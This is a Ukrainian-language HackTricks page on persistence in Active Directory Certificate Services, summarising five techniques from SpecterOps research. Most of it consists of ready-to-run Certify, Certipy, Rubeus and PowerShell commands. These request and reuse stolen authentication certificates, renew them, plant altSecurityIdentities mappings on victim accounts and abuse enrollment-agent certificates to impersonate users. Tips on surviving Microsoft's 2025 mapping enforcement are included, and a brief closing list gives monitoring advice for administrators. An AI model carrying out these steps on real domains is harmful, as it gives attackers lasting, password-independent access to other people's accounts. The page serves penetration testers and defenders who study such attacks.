# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>Закріплення облікового запису в AD CS

{{#include ../../../banners/hacktricks-training.md}}

**Це короткий виклад розділів про закріплення облікових записів із чудового дослідження [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Викрадення облікових даних активного користувача за допомогою сертифікатів — PERSIST1

Якщо користувач може запросити сертифікат, що дає змогу автентифікуватися в домені, зловмисник може скористатися цією можливістю, запросити й викрасти такий сертифікат, щоб закріпитися в мережі. За замовчуванням шаблон `User` в Active Directory дозволяє такі запити, хоча іноді його можуть вимкнути.<sup>[[3]](#references)[[7]](#references)</sup>

За допомогою [Certify](https://github.com/GhostPack/Certify) або [Certipy](https://github.com/ly4k/Certipy) можна знайти ввімкнені шаблони, що дозволяють автентифікацію клієнта, а потім запросити сертифікат:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

Сила сертифіката полягає в тому, що він дає змогу автентифікуватися від імені користувача, якому належить, незалежно від зміни пароля, доки сертифікат залишається чинним.

Можна перетворити PEM на PFX і використати його, щоб отримати TGT:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Примітка: у поєднанні з іншими техніками (див. розділи THEFT) автентифікація на основі сертифіката забезпечує постійний доступ без звернення до LSASS і навіть із контекстів без підвищених привілеїв.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Закріплення на комп’ютері за допомогою сертифікатів — PERSIST2

Якщо зловмисник має підвищені привілеї на вузлі, він може зареєструвати скомпрометований обліковий запис комп’ютера для отримання сертифіката за допомогою стандартного шаблону `Machine`. Автентифікація від імені комп’ютера дає змогу використовувати S4U2Self для локальних служб і забезпечує тривале закріплення на вузлі:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Подовження закріплення за допомогою поновлення сертифікатів — PERSIST3

Зловживання строками дії та поновлення шаблонів сертифікатів дає зловмиснику змогу зберігати доступ упродовж тривалого часу. Якщо у вас є раніше виданий сертифікат і його закритий ключ, ви можете поновити сертифікат до завершення строку дії й отримати нові облікові дані з тривалим строком дії, не залишаючи додаткових артефактів запиту, пов’язаних із початковим суб’єктом.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Практична порада: відстежуйте строки дії файлів PFX, що перебувають у розпорядженні зловмисника, і поновлюйте їх заздалегідь. Поновлення також може призвести до того, що оновлені сертифікати міститимуть сучасне розширення зіставлення SID, завдяки чому вони залишатимуться придатними до використання за суворіших правил зіставлення DC (див. наступний розділ).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Додавання явних зіставлень сертифікатів (altSecurityIdentities) — PERSIST4

Якщо ви можете змінювати атрибут `altSecurityIdentities` цільового облікового запису, то можете явно зіставити контрольований зловмисником сертифікат із цим обліковим записом. Таке закріплення зберігається після зміни пароля, а за використання надійних форматів зіставлення залишається працездатним і за сучасних вимог DC.<sup>[[2]](#references)</sup>

Загальна схема:

1. Отримайте або створіть контрольований вами сертифікат для автентифікації клієнта (наприклад, зареєструйте шаблон `User` від свого імені).
2. Витягніть із сертифіката надійний ідентифікатор (Issuer+Serial, SKI або SHA1-PublicKey).
3. Додайте явне зіставлення для суб’єкта-жертви в `altSecurityIdentities`, використовуючи цей ідентифікатор.
4. Автентифікуйтеся за допомогою свого сертифіката; DC зіставить його із жертвою на основі явного зіставлення.

Приклад (PowerShell) із надійним зіставленням Issuer+Serial:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Потім автентифікуйтеся за допомогою свого PFX. Certipy отримає TGT безпосередньо:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Створення надійних зіставлень `altSecurityIdentities`

На практиці зіставлення **Issuer+Serial** і **SKI** — це найпростіші надійні формати, які можна створити на основі сертифіката, що перебуває в руках зловмисника. Це важливо після **11 лютого 2025 року**, коли контролери домену за замовчуванням переходять у режим **повного примусового застосування** , а слабкі зіставлення перестають бути надійними.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Примітки
- Використовуйте лише надійні типи зіставлень: `X509IssuerSerialNumber`, `X509SKI` або `X509SHA1PublicKey`. Слабкі формати (Subject/Issuer, лише Subject, електронна адреса RFC822) застаріли, і політика контролера домену може їх блокувати.
- Зіставлення працює як для об’єктів **користувачів** , так і для **комп’ютерів** , тому права на запис до `altSecurityIdentities` облікового запису комп’ютера достатні, щоб закріпитися від імені цієї машини.
- Ланцюжок сертифікатів має вести до кореневого сертифіката, якому довіряє контролер домену. Сертифікати корпоративних центрів сертифікації в NTAuth зазвичай є довіреними; у деяких середовищах також довіряють публічним центрам сертифікації.
- Автентифікація Schannel залишається корисною для закріплення, навіть коли PKINIT не працює, оскільки контролеру домену бракує EKU Smart Card Logon або він повертає `KDC_ERR_PADATA_TYPE_NOSUPP`.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>Явні зіставлення `Issuer/SID` у версіях 2025+

На контролерах домену **Windows Server 2022+** із виправленням безпеки від **9 вересня 2025 року** Microsoft додала ще один формат надійного явного зіставлення, привабливий для закріплення, оскільки він продовжує працювати після повторного випуску сертифіката тим самим центром сертифікації:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

З операційного погляду цей формат відрізняється від старіших надійних форматів:
- `Issuer+Serial` фіксує **один конкретний сертифікат**.
- `SKI` / `SHA1-PUKEY` фіксують **одну пару ключів**.
- `Issuer/SID` фіксує **центр сертифікації, що видав сертифікат, + цільовий SID**, тож оновлені або повторно видані сертифікати від того самого центру продовжують працювати без повторного редагування `altSecurityIdentities`.

Вимоги й застереження
- Сертифікат, який подається для входу, має містити SID цільового облікового запису в розширенні безпеки SID.
- Цей формат не підходить для сертифікатів типу `ESC9` / `ESC16`, у яких відсутнє розширення SID; у таких випадках використовуйте `Issuer+Serial`, `SKI` або `SHA1-PUKEY`.

Докладніше про слабкі явні зіставлення та шляхи атак див.:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Агент реєстрації як засіб закріплення — PERSIST5

Якщо вам вдалося отримати дійсний сертифікат агента запитів на сертифікати/агента реєстрації, ви можете за бажанням випускати нові сертифікати для входу від імені користувачів і зберігати PFX агента офлайн як засіб закріплення. Послідовність зловживання:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Щоб усунути це закріплення, потрібно відкликати сертифікат агента або його дозволи на використання шаблону.

Практичні примітки
- Сучасні версії `Certipy` підтримують параметри `-on-behalf-of` і `-renew`, тож зловмисник, який має PFX агента реєстрації, може випускати, а згодом поновлювати кінцеві сертифікати, не взаємодіючи повторно з початковим цільовим обліковим записом.<sup>[[4]](#references)</sup>
- Якщо отримати TGT на основі PKINIT неможливо, отриманий сертифікат, виданий від імені користувача, усе одно можна використовувати для автентифікації Schannel за допомогою `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>Використання збережених сертифікатів, якщо PKINIT не працює

Якщо контролер домену не має сертифіката, придатного для входу за допомогою смарт-картки, вхід із сертифікатом через PKINIT може завершитися помилкою `KDC_ERR_PADATA_TYPE_NOSUPP`. Це **не** позбавляє можливості закріпитися: той самий PFX часто все ще можна використовувати для доступу до LDAP з автентифікацією Schannel.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Це особливо корисно після PERSIST4/PERSIST5, оскільки можна продовжувати роботу з Linux/macOS і поєднувати це з іншими діями для закріплення в каталозі, наприклад додаванням [тіньових облікових даних](../acl-persistence-abuse/shadow-credentials.md) або редагуванням атрибутів делегування, доступних для запису.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>Посилене застосування зіставлення сертифікатів у 2025 році: вплив на закріплення

У Microsoft KB5014754 запроваджено посилене застосування зіставлення сертифікатів на контролерах домену. Починаючи з **11 лютого 2025 року**, контролери домену за замовчуванням використовують **повний режим застосування** для слабких/неоднозначних зіставлень, а після оновлення безпеки від **9 вересня 2025 року** оновлені контролери домену більше не підтримують попередній резервний режим сумісності.<sup>[[1]](#references)</sup> Практичні наслідки:

- Сертифікати, видані до 2022 року, у яких немає розширення зіставлення SID, можуть не проходити неявне зіставлення, коли контролери домену працюють у повному режимі застосування. Зловмисники можуть зберегти доступ, поновивши сертифікати через AD CS (щоб отримати розширення SID) або додавши надійне явне зіставлення в `altSecurityIdentities` (PERSIST4).
- Явні зіставлення з використанням надійних форматів (`Issuer+Serial`, `SKI`, `SHA1-PUKEY` і, на сучасних контролерах домену, `Issuer/SID`) і надалі працюють. Слабкі формати (Issuer/Subject, лише Subject, RFC822) можуть блокуватися, тому їх не слід використовувати для закріплення.
- Якщо слабкі зіставлення, схоже, досі працюють, вважайте, що ви натрапили на контролер домену без виправлень або з іншою конфігурацією, а не надійний шлях довгострокового закріплення.
- Шляхи видачі на кшталт `ESC9` / `ESC16`, які вимикають розширення SID, роблять `Issuer/SID` непридатним для використання, тож практичним варіантом закріплення стає резервне надійне зіставлення або поновлення за звичайним шаблоном.

Адміністраторам слід відстежувати та сповіщати про:
- Зміни в `altSecurityIdentities` і видачу/поновлення сертифікатів Enrollment Agent і User.
- Журнали видачі CA щодо запитів від імені інших користувачів і нетипових шаблонів поновлення.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Підтримка Microsoft – KB5014754: зміни автентифікації на основі сертифікатів на контролерах домену Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – техніка зловживання ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [Вікі GhostPack/Certify – техніки закріплення облікових записів](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Вікі Certipy – довідник команд](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – автентифікація за допомогою сертифікатів, коли PKINIT не підтримується](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – представлення нового Issuer/SID AltSecID](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned: зловживання службами сертифікатів Active Directory](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
